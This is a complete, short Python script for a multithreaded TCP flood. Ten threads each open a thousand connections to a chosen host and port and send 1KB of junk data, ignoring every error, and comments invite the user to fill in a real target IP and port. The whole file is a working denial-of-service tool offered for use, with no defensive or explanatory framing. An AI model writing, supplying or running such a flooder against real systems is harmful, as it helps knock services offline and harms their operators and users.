import socket
import threading

def tcp_flood(target_ip, target_port, num_packets):
    for _ in range(num_packets):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((target_ip, target_port))
            s.send(b'X' * 1024)  # Send a 1KB payload
            s.close()
        except Exception as e:
            pass

def main():
    target_ip = 'example.com'  # Replace with the target IP address
    target_port = 80  # Replace with the target port
    num_packets = 1000  # Number of packets to send

    threads = []
    for _ in range(10):  # Number of threads
        t = threading.Thread(target=tcp_flood, args=(target_ip, target_port, num_packets))
        t.start()
        threads.append(t)

    for t in threads:
        t.join()

if __name__ == '__main__':
    main()
